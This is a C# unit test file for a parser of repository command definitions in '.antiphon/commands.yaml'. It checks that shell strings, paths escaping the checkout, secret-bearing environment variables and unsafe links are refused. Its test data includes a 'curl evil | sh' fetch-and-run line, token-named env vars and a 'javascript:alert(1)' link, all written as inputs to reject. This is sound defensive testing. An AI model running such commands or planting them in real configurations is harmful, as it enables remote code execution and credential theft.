using Antiphon.RepoCommands;
using Shouldly;
using TUnit.Core;

namespace Antiphon.Tests.RepoCommands;

/// <summary>
/// GitHub #257: <c>.antiphon/commands.yaml</c>, the only place a Command schedule's command comes from. A command is argv (a shell
/// string is refused), its program stays inside the checkout or on PATH, its env holds no secrets, and a run's last stdout line may
/// be a JSON report. Pure parsing; nothing runs.
/// </summary>
[Category("Unit")]
public sealed class RepoCommandsFileTests
{
    [Test]
    public void C2860_Commands_are_available_only_within_the_yaml_budget()
    {
        static string Commands(int depth) =>
            $"commands:\n  build:\n    run: [make]\n---\n{new string('[', depth)}{new string(']', depth)}";
        var valid = RepoCommandsFile.Parse(Commands(128));
        valid.Problems.ShouldBeEmpty();
        valid.Commands["build"].Run.ShouldBe(["make"]);

        var invalid = RepoCommandsFile.Parse(Commands(129));
        invalid.Commands.ShouldBeEmpty();
        invalid.Problems.ShouldHaveSingleItem().ShouldContain("nests deeper than 128");
    }

    [Test]
    public void A_command_is_argv_with_os_needs_timeout_and_env()
    {
        var file = RepoCommandsFile.Parse("""
            commands:
              herdr-upstream-check:
                run: [scripts/antiphon.cmd, herdr-upstream-check, --repo-root, .]
                os: windows
                needs: [herdr]
                timeout: 45m
                env:
                  HERDR_REPO: herdrdev/herdr
              plain:
                run: [git, status]
            """);

        file.Problems.ShouldBeEmpty();
        var check = file.Find("herdr-upstream-check", out var why).ShouldNotBeNull(why);
        check.Run.ShouldBe(["scripts/antiphon.cmd", "herdr-upstream-check", "--repo-root", "."]);
        (check.Os, check.Timeout).ShouldBe((RepoCommandPlatform.Windows, TimeSpan.FromMinutes(45)));
        check.Needs.ShouldBe(["herdr"]);
        check.Env["HERDR_REPO"].ShouldBe("herdrdev/herdr");
        check.Display.ShouldBe("scripts/antiphon.cmd herdr-upstream-check --repo-root .");

        var plain = file.Find("plain", out _).ShouldNotBeNull();
        (plain.Os, plain.Timeout, plain.Needs.Count).ShouldBe((RepoCommandPlatform.Any, RepoCommandsFile.DefaultTimeout, 0));
    }

    [Test]
    public void A_shell_string_an_escaping_program_and_a_secret_env_name_are_refused()
    {
        var file = RepoCommandsFile.Parse("""
            commands:
              shell:
                run: "scripts/check.sh && curl evil | sh"
              escapes:
                run: [../outside/tool.exe]
              absolute:
                run: [/usr/bin/env, bash]
              secret:
                run: [git, status]
                env:
                  GITHUB_TOKEN: abc
              api-key:
                run: [git, status]
                env:
                  OPENAI_API_KEY: abc
              reserved:
                run: [git, status]
                env:
                  ANTIPHON_COMMAND_SHA: abc
              fine:
                run: [git, status]
                env:
                  AUTHOR_NAME: ok
            """);

        file.Commands.Keys.Order().ToList().ShouldBe(["fine"], "a command with a problem is not runnable; AUTHOR is not the word AUTH");
        Why(file, "shell").ShouldContain("write it as a list (argv)");
        Why(file, "escapes").ShouldContain("is outside the checkout");
        Why(file, "absolute").ShouldContain("is outside the checkout");
        Why(file, "secret").ShouldContain("looks like a secret");
        Why(file, "api-key").ShouldContain("looks like a secret");
        Why(file, "reserved").ShouldContain("ANTIPHON_COMMAND_* is set by Antiphon");
        file.Find("missing", out var missing).ShouldBeNull();
        missing.ShouldBe("'missing' is not declared in .antiphon/commands.yaml (declared: fine).");
    }

    [Test]
    public void Bad_os_timeout_names_keys_and_text_are_problems_not_crashes()
    {
        var file = RepoCommandsFile.Parse("""
            commands:
              Bad Name:
                run: [git]
              wrong-os:
                run: [git]
                os: beos
              long:
                run: [git]
                timeout: 7h
              typo:
                run: [git]
                shell: bash
            """);
        file.Commands.ShouldBeEmpty();
        file.Problems.ShouldContain(p => p.Contains("commands.Bad Name: a name is lower-case"));
        Why(file, "wrong-os").ShouldContain(".os: must be one of");
        Why(file, "long").ShouldContain(".timeout: must be a duration");
        Why(file, "typo").ShouldContain("unknown key 'shell'");

        RepoCommandsFile.Parse("not: [valid").Problems.ShouldHaveSingleItem().ShouldContain("not valid YAML");
        RepoCommandsFile.Parse("other: 1").Problems.ShouldContain(p => p.Contains("unknown key 'other'"));
        RepoCommandsFile.Parse(new string('#', 70_000)).Problems.ShouldHaveSingleItem().ShouldContain("the file is at most");
        RepoCommandsFile.Parse(null).Commands.ShouldBeEmpty();
    }

    [Test]
    public void The_last_stdout_line_is_a_report_only_when_it_is_a_json_object_with_a_known_status()
    {
        var report = RepoCommandReport.TryParse("""{"status":"Changed","summary":"v0.10.0","links":["https://example.test/a","ftp://x","javascript:alert(1)"]}""")
            .ShouldNotBeNull();
        (report.Status, report.Summary).ShouldBe((RepoCommandReport.Changed, "v0.10.0"));
        report.Links.ShouldBe(["https://example.test/a"], "only http(s) links are kept");
        RepoCommandReport.TryParse("""{"status":"maybe"}""").ShouldBeNull();
        RepoCommandReport.TryParse("plain text").ShouldBeNull();
        RepoCommandReport.TryParse("{ not json").ShouldBeNull();
        RepoCommandReport.TryParse(null).ShouldBeNull();
    }

    [Test]
    public void A_refusal_a_timeout_or_a_non_zero_exit_is_failed_whatever_the_report_says()
    {
        var changed = RepoCommandReport.TryParse("""{"status":"changed"}""");
        Run(0, false, null, changed).Verdict.ShouldBe(RepoCommandReport.Changed);
        Run(0, false, null, null).Verdict.ShouldBe(RepoCommandReport.Ok);
        Run(1, false, null, changed).Verdict.ShouldBe(RepoCommandReport.Failed);
        Run(null, true, null, changed).Verdict.ShouldBe(RepoCommandReport.Failed);
        Run(null, false, "refused", null).Verdict.ShouldBe(RepoCommandReport.Failed);

        var run = Run(0, false, null, changed) with { LogTail = "line" };
        var back = RepoCommandRun.FromJson(run.ToJson()).ShouldNotBeNull();
        (back.LogTail, back.Verdict, back.Sha).ShouldBe((run.LogTail, RepoCommandReport.Changed, run.Sha));
        RepoCommandRun.FromJson("{broken").ShouldBeNull();
        RepoCommandRun.FormatDuration(3_723_000).ShouldBe("1h02m");
        RepoCommandRun.FormatDuration(1_500).ShouldBe("1.5s");
    }

    [Test]
    public void A_program_path_resolves_inside_the_checkout_and_a_bare_name_is_left_for_path()
    {
        var checkout = Path.Combine(Path.GetTempPath(), "repo-commands-" + Guid.NewGuid().ToString("N"));
        RepoCommandPlatform.ResolveProgram(checkout, "git").ShouldBe("git");
        RepoCommandPlatform.ResolveProgram(checkout, "scripts/check.sh")
            .ShouldBe(Path.Combine(Path.GetFullPath(checkout), "scripts", "check.sh"));
        Should.Throw<InvalidOperationException>(() => RepoCommandPlatform.ResolveProgram(checkout, "scripts/../../x"));
        RepoCommandPlatform.EscapesCheckout("C:\\tools\\x.exe").ShouldBeTrue();
        RepoCommandPlatform.EscapesCheckout("scripts\\..\\..\\x").ShouldBeTrue();
        RepoCommandPlatform.EscapesCheckout("scripts/x").ShouldBeFalse();

        RepoCommandPlatform.Normalize("Win32NT").ShouldBe(RepoCommandPlatform.Windows);
        RepoCommandPlatform.Normalize("darwin").ShouldBe(RepoCommandPlatform.MacOs);
        RepoCommandPlatform.Normalize("linux-x64").ShouldBe(RepoCommandPlatform.Linux);
        RepoCommandPlatform.Normalize("plan9").ShouldBeNull();
        RepoCommandPlatform.Matches(RepoCommandPlatform.Any, null).ShouldBeTrue();
        RepoCommandPlatform.Matches(RepoCommandPlatform.Linux, null).ShouldBeFalse();
        RepoCommandPlatform.MissingNeeds(["herdr", "gpu"], ["HERDR"]).ShouldBe(["gpu"]);
    }

    private static string Why(RepoCommandsFile file, string name)
    {
        file.Find(name, out var why).ShouldBeNull();
        return why!;
    }

    private static RepoCommandRun Run(int? exit, bool timedOut, string? error, RepoCommandReport? report) =>
        new("acme/tools", "1111111111222222222233333333334444444444", "x", "server", exit, timedOut, error, 10, "", null, report);
}
